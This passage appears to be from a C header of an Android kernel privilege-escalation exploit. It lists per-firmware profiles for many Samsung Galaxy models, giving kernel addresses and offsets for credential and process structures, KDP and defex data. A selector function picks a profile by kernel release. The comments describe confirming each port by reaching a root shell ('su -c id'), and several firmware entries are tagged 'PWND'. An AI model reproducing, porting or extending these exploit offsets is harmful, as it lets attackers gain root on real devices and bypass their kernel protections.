         * Derived by tools/port/port.py from boot_16.img:
         *   timer  BL at 0xffffffc080196ac8 -> kmem_cache_alloc (return 0xffffffc080196acc)
         *   task   copy_process+0xcf4
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc080196acc
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.6.127-android15-8-p51d15ae-abogkiS938BXXSEDZL1-4k",
        "SM-S938B (S25 Ultra) / S938BXXSEDZL1 6.6.127",
        0,
        0, 0, 0, 0,
        0xffffffc080196accULL, 0x196accULL,
        0x0ULL, 0xacc74ULL,
        0xe49c8ULL,
        0xffffffc0825a0810ULL,
        0xffffffc08235f220ULL,
        0xffffffc08235ef90ULL,
        0xffffffc082360780ULL,
        0xffffffc082360d18ULL,
        0x100ULL, 0xb0ULL, 0xc0ULL, 0x8a0ULL, 4, 1,
        0xffffffc082624f80ULL,
    },
    {
        /*
         * SM-S936U (S25+) / S936USQSEDZK6 6.6.127
         *
         * 6.6.127-android15-8-pe50fe77-abogkiS936USQSEDZK6-4k
         */
        "6.6.127-android15-8-pe50fe77-abogkiS936USQSEDZK6-4k",
        "SM-S936U (S25+) / S936USQSEDZK6 6.6.127",
        0,
        0, 0, 0, 0,
        0xffffffc080196accULL, 0x196accULL,
        0x0ULL, 0xacc74ULL,
        0xe49c8ULL,
        0xffffffc0825a0810ULL,
        0xffffffc08235f220ULL,
        0xffffffc08235ef90ULL,
        0xffffffc082360780ULL,
        0xffffffc082360d18ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x8a0ULL, 4, 1,
        0xffffffc082624f80ULL,
    },
    {
        /*
         * SM-A366B (A36) / A366BXXSDDZK4 6.6.118
         *
         * 6.6.118-android15-8-34442516-user-abA366BXXSDDZK4-4k
         *
         * Derived by tools/port/port.py from boot_17.img:
         *   timer  BL at 0xffffffc0801965ac -> kmem_cache_alloc (return 0xffffffc0801965b0)
         *   task   copy_process+0xce4
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0801965b0
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.6.118-android15-8-34442516-user-abA366BXXSDDZK4-4k",
        "SM-A366B (A36) / A366BXXSDDZK4 6.6.118",
        0,
        0, 0, 0, 0,
        0xffffffc0801965b0ULL, 0x1965b0ULL,
        0x0ULL, 0xacbf8ULL,
        0xe480cULL,
        0xffffffc08254c5d8ULL,
        0xffffffc08230f2a0ULL,
        0xffffffc08230f010ULL,
        0xffffffc082310800ULL,
        0xffffffc082310cb8ULL,
        0x100ULL, 0xb0ULL, 0xc0ULL, 0x8a0ULL, 4, 1,
        0xffffffc0825d0bf0ULL,
    },
    {
        /*
         * SM-A245F (A24) / A245FXXSEGZK2 6.12.69
         *
         * 6.12.69-android16-6-abA245FXXSEGZK2-4k
         *
         * Derived by tools/port/port.py from Image_18:
         *   timer  BL at 0xffffffc0801f56e0 -> kmem_cache_alloc_noprof (return 0xffffffc0801f56e4)
         *   task   copy_process+0xd30
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0801f56e4
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-abA245FXXSEGZK2-4k",
        "SM-A245F (A24) / A245FXXSEGZK2 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc0801f56e4ULL, 0x1f56e4ULL,
        0x0ULL, 0xdcad4ULL,
        0x11a818ULL,
        0xffffffc0828adb08ULL,
        0xffffffc082622280ULL,
        0xffffffc082622008ULL,
        0xffffffc082623748ULL,
        0xffffffc082623c40ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc0829321e0ULL,
    },
    {
        /*
         * SM-X920 / X920XXSBEZK3 6.1.162
         *
         * 6.1.162-android14-11-abX920XXSBEZK3
         *
         * Derived by tools/port/port.py from Image_19:
         *   timer  BL at 0xffffffc0081931f8 -> kmem_cache_alloc (return 0xffffffc0081931fc)
         *   task   copy_process+0x1fd0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0081931fc
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.1.162-android14-11-abX920XXSBEZK3",
        "SM-X920 / X920XXSBEZK3 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc0081931fcULL, 0x1931fcULL,
        0x0ULL, 0xac0bcULL,
        0xe50ccULL,
        0xffffffc00a4902b8ULL,
        0xffffffc00a1d06c0ULL,
        0xffffffc00a1d0430ULL,
        0xffffffc00a1d19e0ULL,
        0xffffffc00a1d1e98ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a5148d0ULL,
    },
    {
        /*
         * SM-S948U (S26 Ultra) / S948USQU7ZZLF Beta 3 Hotfix (PWND)
         *
         * 6.12.69-android16-6-p79489ee-abogkiS948USQU7ZZLF-4k
         *
         * Derived by tools/port/port.py from Image_20:
         *   timer  BL at 0xffffffc08037d31c -> kmem_cache_alloc_noprof (return 0xffffffc08037d320)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037d320
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p79489ee-abogkiS948USQU7ZZLF-4k",
        "SM-S948U (S26 Ultra) / S948USQU7ZZLF Beta 3 Hotfix (PWND)",
        1,
        0, 0, 0, 0,
        0xffffffc08037d320ULL, 0x17d320ULL,
        0x0ULL, 0x1a9778ULL,
        0x13c9b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-S938B (S25 Ultra) / S938BXXUCDZIF 6.6.127
         *
         * 6.6.127-android15-8-p33f4ffe-abogkiS938BXXUCDZIF-4k
         *
         * Derived by tools/port/port.py from Image_21:
         *   timer  BL at 0xffffffc0801962ac -> kmem_cache_alloc (return 0xffffffc0801962b0)
         *   task   copy_process+0xcf4
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc0801962b0
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.6.127-android15-8-p33f4ffe-abogkiS938BXXUCDZIF-4k",
        "SM-S938B (S25 Ultra) / S938BXXUCDZIF 6.6.127",
        0,
        0, 0, 0, 0,
        0xffffffc0801962b0ULL, 0x1962b0ULL,
        0x0ULL, 0xac474ULL,
        0xe41acULL,
        0xffffffc0825a0810ULL,
        0xffffffc08235f220ULL,
        0xffffffc08235ef90ULL,
        0xffffffc082360780ULL,
        0xffffffc082360d18ULL,
        0x100ULL, 0xb0ULL, 0xc0ULL, 0x8a0ULL, 4, 1,
        0xffffffc082624f80ULL,
    },
    {
        /*
         * SM-S942U (S26) / S942USQU7ZZLF Beta 3 Hotfix (PWND)
         *
         * 6.12.69-android16-6-p79489ee-abogkiS942USQU7ZZLF-4k
         *
         * Derived by tools/port/port.py from Image_22:
         *   timer  BL at 0xffffffc08037d31c -> kmem_cache_alloc_noprof (return 0xffffffc08037d320)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037d320
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p79489ee-abogkiS942USQU7ZZLF-4k",
        "SM-S942U (S26) / S942USQU7ZZLF Beta 3 Hotfix (PWND)",
        1,
        0, 0, 0, 0,
        0xffffffc08037d320ULL, 0x17d320ULL,
        0x0ULL, 0x1a9778ULL,
        0x13c9b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-S947U (S26+) / S947USQU7ZZLF Beta 3 Hotfix (PWND)
         *
         * 6.12.69-android16-6-p79489ee-abogkiS947USQU7ZZLF-4k
         *
         * Derived by tools/port/port.py from kernel_23.bin:
         *   timer  BL at 0xffffffc08037d31c -> kmem_cache_alloc_noprof (return 0xffffffc08037d320)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037d320
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p79489ee-abogkiS947USQU7ZZLF-4k",
        "SM-S947U (S26+) / S947USQU7ZZLF Beta 3 Hotfix (PWND)",
        1,
        0, 0, 0, 0,
        0xffffffc08037d320ULL, 0x17d320ULL,
        0x0ULL, 0x1a9778ULL,
        0x13c9b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-S947B (S26+) / S947BXXU7ZZLF Beta 3 Hotfix (PWND)
         *
         * 6.12.69-android16-6-pef2bbf9-abogkiS947BXXU7ZZLF-4k
         * #1 SMP PREEMPT Thu Dec 17 02:16:27 UTC 2026
         *
         * Derived by tools/port/port.py from boot_new1.img:
         *   timer  BL at 0xffffffc08037e938 -> kmem_cache_alloc_noprof (return 0xffffffc08037e93c)
         *   task   copy_process+0x154, cred prepare_creds+0x28
         *   kdp config embedded; defex hash 0xffffffc082a569a0
         * 99491 reuses S947BXXU7ZZLC layout (same pef2bbf9 family).
         * Set verified = 1 only after a device run reaches KSU_CHAIN_OK with su -c id.
         */
        "6.12.69-android16-6-pef2bbf9-abogkiS947BXXU7ZZLF-4k",
        "SM-S947B (S26+) / S947BXXU7ZZLF Beta 3 Hotfix (PWND)",
        0,
        0, 0, 0, 0,
        0xffffffc08037e93cULL, 0x17e93cULL,
        0x0ULL, 0x1c9968ULL,
        0x148f9cULL,
        0xffffffc0829d1e50ULL,
        0xffffffc082742358ULL,
        0xffffffc0827420e0ULL,
        0xffffffc082743820ULL,
        0xffffffc082743d18ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a569a0ULL,
    },
    {
        /*
         * SM-S948N (S26 Ultra) / S948NKSU7ZZLF Beta 3 Hotfix (PWND)
         *
         * 6.12.69-android16-6-p79489ee-abogkiS948NKSU7ZZLF-4k
         *
         * Derived by tools/port/port.py from kernel_24.bin:
         *   timer  BL at 0xffffffc08037d31c -> kmem_cache_alloc_noprof (return 0xffffffc08037d320)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037d320
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p79489ee-abogkiS948NKSU7ZZLF-4k",
        "SM-S948N (S26 Ultra) / S948NKSU7ZZLF Beta 3 Hotfix (PWND)",
       1,
        0, 0, 0, 0,
        0xffffffc08037d320ULL, 0x17d320ULL,
        0x0ULL, 0x1a9778ULL,
        0x13c9b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-S921U (S24) / S921USQU6EZIF 6.1.162
         *
         * 6.1.162-android14-11-34343818-abS921USQU6EZIF
         *
         * Derived by tools/port/port.py from kernel_26.bin:
         *   timer  BL at 0xffffffc00819393c -> kmem_cache_alloc (return 0xffffffc008193940)
         *   task   copy_process+0x1fd0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc008193940
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.1.162-android14-11-34343818-abS921USQU6EZIF",
        "SM-S921U (S24) / S921USQU6EZIF 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc008193940ULL, 0x193940ULL,
        0x0ULL, 0xac27cULL,
        0xe5308ULL,
        0xffffffc00a542618ULL,
        0xffffffc00a280ac0ULL,
        0xffffffc00a280830ULL,
        0xffffffc00a281de0ULL,
        0xffffffc00a282298ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a5c6d08ULL,
    },
    {
        /*
         * SM-S921U (S24) / S921USQS6EZK1 6.1.162
         *
         * 6.1.162-android14-11-34343818-abS921USQS6EZK1
         *
         * Derived by tools/port/port.py from kernel_28.bin:
         *   timer  BL at 0xffffffc008193958 -> kmem_cache_alloc (return 0xffffffc00819395c)
         *   task   copy_process+0x1fd0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc00819395c
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.1.162-android14-11-34343818-abS921USQS6EZK1",
        "SM-S921U (S24) / S921USQS6EZK1 6.1.162",
        0,
        0, 0, 0, 0,
        0xffffffc00819395cULL, 0x19395cULL,
        0x0ULL, 0xac27cULL,
        0xe5324ULL,
        0xffffffc00a542618ULL,
        0xffffffc00a280ac0ULL,
        0xffffffc00a280830ULL,
        0xffffffc00a281de0ULL,
        0xffffffc00a282298ULL,
        0x108ULL, 0xb0ULL, 0xc0ULL, 0x838ULL, 4, 1,
        0xffffffc00a5c6d08ULL,
    },
    {
        /*
         * SM-S938B (S25 Ultra) / S938BXXU5BYI3 6.6.77
         *
         * 6.6.77-android15-8-31998796-abogkiS938BXXU5BYI3-4k
         *
         * Derived by tools/port/port.py from kernel_29.bin:
         *   timer  BL at 0xffffffc080193eec -> kmem_cache_alloc (return 0xffffffc080193ef0)
         *   task   copy_process+0xcb0
         *   cred   prepare_creds+0x1c
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc080193ef0
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.6.77-android15-8-31998796-abogkiS938BXXU5BYI3-4k",
        "SM-S938B (S25 Ultra) / S938BXXU5BYI3 6.6.77",
        0,
        0, 0, 0, 0,
        0xffffffc080193ef0ULL, 0x193ef0ULL,
        0x0ULL, 0xab154ULL,
        0xe2a64ULL,
        0xffffffc082429480ULL,
        0xffffffc0821ff418ULL,
        0xffffffc0821ff188ULL,
        0xffffffc082200978ULL,
        0xffffffc082200f10ULL,
        0x100ULL, 0xb0ULL, 0xc0ULL, 0x8a0ULL, 4, 1,
        0xffffffc08246cbe8ULL,
    },
    {
        /*
         * SM-S948B (S26 Ultra) / S948BXXU7ZZLF Beta 3 Hotfix (PWND)
         *
         * 6.12.69-android16-6-p79489ee-abogkiS948BXXU7ZZLF-4k
         *
         * Derived by tools/port/port.py from kernel_27.bin:
         *   timer  BL at 0xffffffc08037d31c -> kmem_cache_alloc_noprof (return 0xffffffc08037d320)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037d320
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-p79489ee-abogkiS948BXXU7ZZLF-4k",
        "SM-S948B (S26 Ultra) / S948BXXU7ZZLF Beta 3 Hotfix (PWND)",
        1,
        0, 0, 0, 0,
        0xffffffc08037d320ULL, 0x17d320ULL,
        0x0ULL, 0x1a9778ULL,
        0x13c9b0ULL,
        0xffffffc0829aef18ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a33a60ULL,
    },
    {
        /*
         * SM-S948B (S26 Ultra) / S948BXXS4BZIG 6.12.69
         *
         * 6.12.69-android16-6-pb4d3caf-abogkiS948BXXS4BZIG-4k
         *
         * Derived by tools/port/port.py from kernel_31.bin:
         *   timer  BL at 0xffffffc08037f21c -> kmem_cache_alloc_noprof (return 0xffffffc08037f220)
         *   task   copy_process+0x154
         *   cred   prepare_creds+0x28
         *   kdp    config, config embedded
         *
         * Set verified = 1 only after a device run reaches 0xffffffc08037f220
         * KSU_CHAIN_OK with su -c id; see docs/porting.md.
         */
        "6.12.69-android16-6-pb4d3caf-abogkiS948BXXS4BZIG-4k",
        "SM-S948B (S26 Ultra) / S948BXXS4BZIG 6.12.69",
        0,
        0, 0, 0, 0,
        0xffffffc08037f220ULL, 0x17f220ULL,
        0x0ULL, 0x1c5860ULL,
        0x145e7cULL,
        0xffffffc0829aeec8ULL,
        0xffffffc0827222e0ULL,
        0xffffffc082722068ULL,
        0xffffffc0827237a8ULL,
        0xffffffc082723ca0ULL,
        0x100ULL, 0xb8ULL, 0xc0ULL, 0x900ULL, 8, 1,
        0xffffffc082a334e0ULL,
    },
};

static const struct cve98260_profile *cve98260_active_profile;

static const struct cve98260_profile *cve98260_profile_select(void)
{
    struct utsname u;
    const char *override = getenv("CVE98260_RELEASE");
    const char *release;
    const char *version = NULL;
    size_t i;
    const struct cve98260_profile *fallback = NULL;

    /*
     * A proot/chroot reports the container's release string, not the host
     * kernel's.  Diagnostics may pin the real release explicitly; exploit
     * runs never need this and always use uname().
     */
    if (override && *override) {
        release = override;
    } else {
        if (uname(&u) != 0)
            return NULL;
        release = u.release;
        version = u.version;
    }
    for (i = 0; i < sizeof(cve98260_profiles) / sizeof(cve98260_profiles[0]); i++) {
        const struct cve98260_profile *p = &cve98260_profiles[i];
        if (strcmp(release, p->release) != 0)
            continue;
        if (p->version && p->version[0]) {
            if (version && strstr(version, p->version))
                return p;
            continue;
        }
        if (!fallback)
            fallback = p;
    }
    return fallback;
}

#endif /* CVE98260_KERNEL_PROFILE_H */
